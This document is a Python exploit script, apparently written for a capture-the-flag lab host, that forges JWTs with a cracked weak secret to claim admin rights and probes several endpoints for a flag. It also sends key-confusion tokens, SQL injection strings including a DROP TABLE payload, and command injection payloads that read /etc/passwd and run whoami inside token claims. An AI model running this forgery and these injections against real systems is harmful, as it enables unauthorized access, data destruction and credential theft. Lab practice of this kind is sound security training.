#!/usr/bin/env python3
import requests
import json
import jwt
import base64

BASE_URL = "http://hackme2.vulnmachines.com:9010"
USERNAME = "vulnmachines"
PASSWORD = "vulnmachines"

def login():
    """Login and get JWT token"""
    response = requests.post(f"{BASE_URL}/auth", 
                           json={"username": USERNAME, "password": PASSWORD},
                           headers={"Content-Type": "application/json"})
    
    if response.status_code == 200:
        return response.json().get('access_token')
    return None

def decode_jwt(token):
    """Decode JWT without verification"""
    parts = token.split('.')
    header = json.loads(base64.urlsafe_b64decode(parts[0] + '=='))
    payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))
    return header, payload

def challenge2_admin_access():
    """Challenge 2: Get admin access"""
    print("=== Challenge 2: Admin Access ===")
    
    token = login()
    header, payload = decode_jwt(token)
    
    # Since algorithm none doesn't work, let's try forging with the weak secret
    weak_secret = "052850"
    
    # Try different payload modifications
    modifications = [
        {"role": "admin"},
        {"admin": True},
        {"is_admin": True},
        {"identity": 0},  # Maybe admin is user 0?
        {"identity": "admin"},
        {"username": "admin"},
        {"user": "admin"},
    ]
    
    for mod in modifications:
        new_payload = payload.copy()
        new_payload.update(mod)
        
        # Create new token with weak secret
        new_token = jwt.encode(new_payload, weak_secret, algorithm='HS256')
        
        print(f"\n[*] Testing modification: {mod}")
        
        # Test against different endpoints
        endpoints = ["/show", "/admin", "/flag", "/challenge"]
        
        for endpoint in endpoints:
            headers = {
                "Authorization": f"JWT {new_token}"
            }
            
            response = requests.get(f"{BASE_URL}{endpoint}", headers=headers)
            print(f"[*] {endpoint}: {response.text}")
            
            if "admin" in response.text.lower() or "flag" in response.text.lower() or "successfully" in response.text.lower():
                print(f"\n[!] SUCCESS on {endpoint}!")
                print(f"[!] Response: {response.text}")
                if "{" in response.text:
                    print(f"\n[!] FLAG FOUND: {response.text}")
                return

def challenge3_exploration():
    """Challenge 3: Explore for additional vulnerabilities"""
    print("\n=== Challenge 3: Additional Exploration ===")
    
    token = login()
    weak_secret = "052850"
    
    # Try key confusion attack
    print("\n[*] Trying key confusion attack...")
    
    # Try using public key as HMAC secret
    public_keys = ["public", "pubkey", "key.pub", "rsa.pub"]
    
    for key in public_keys:
        try:
            new_token = jwt.encode({"identity": 1, "role": "admin"}, key, algorithm='HS256')
            headers = {"Authorization": f"JWT {new_token}"}
            response = requests.get(f"{BASE_URL}/show", headers=headers)
            print(f"[*] Key '{key}': {response.text}")
        except:
            pass
    
    # Try SQL injection in JWT claims
    print("\n[*] Trying SQL injection in JWT claims...")
    
    sql_payloads = [
        "1' OR '1'='1",
        "1 UNION SELECT * FROM users--",
        "admin'--",
        "1; DROP TABLE users--"
    ]
    
    for sql in sql_payloads:
        payload = {"identity": sql}
        new_token = jwt.encode(payload, weak_secret, algorithm='HS256')
        headers = {"Authorization": f"JWT {new_token}"}
        response = requests.get(f"{BASE_URL}/show", headers=headers)
        print(f"[*] SQL payload '{sql}': {response.text}")
    
    # Try command injection
    print("\n[*] Trying command injection...")
    
    cmd_payloads = [
        "1; cat /flag",
        "1 && cat /etc/passwd",
        "1 | whoami"
    ]
    
    for cmd in cmd_payloads:
        payload = {"identity": cmd}
        new_token = jwt.encode(payload, weak_secret, algorithm='HS256')
        headers = {"Authorization": f"JWT {new_token}"}
        response = requests.get(f"{BASE_URL}/show", headers=headers)
        print(f"[*] Command payload '{cmd}': {response.text}")

def main():
    print("JWT Advanced Exploitation")
    print(f"Target: {BASE_URL}\n")
    
    # Already solved Challenge 1: weak secret is 052850, 4 users
    print("[!] Challenge 1 SOLVED: Weak secret='052850', 4 users")
    
    # Challenge 2
    challenge2_admin_access()
    
    # Challenge 3
    challenge3_exploration()

if __name__ == "__main__":
    main()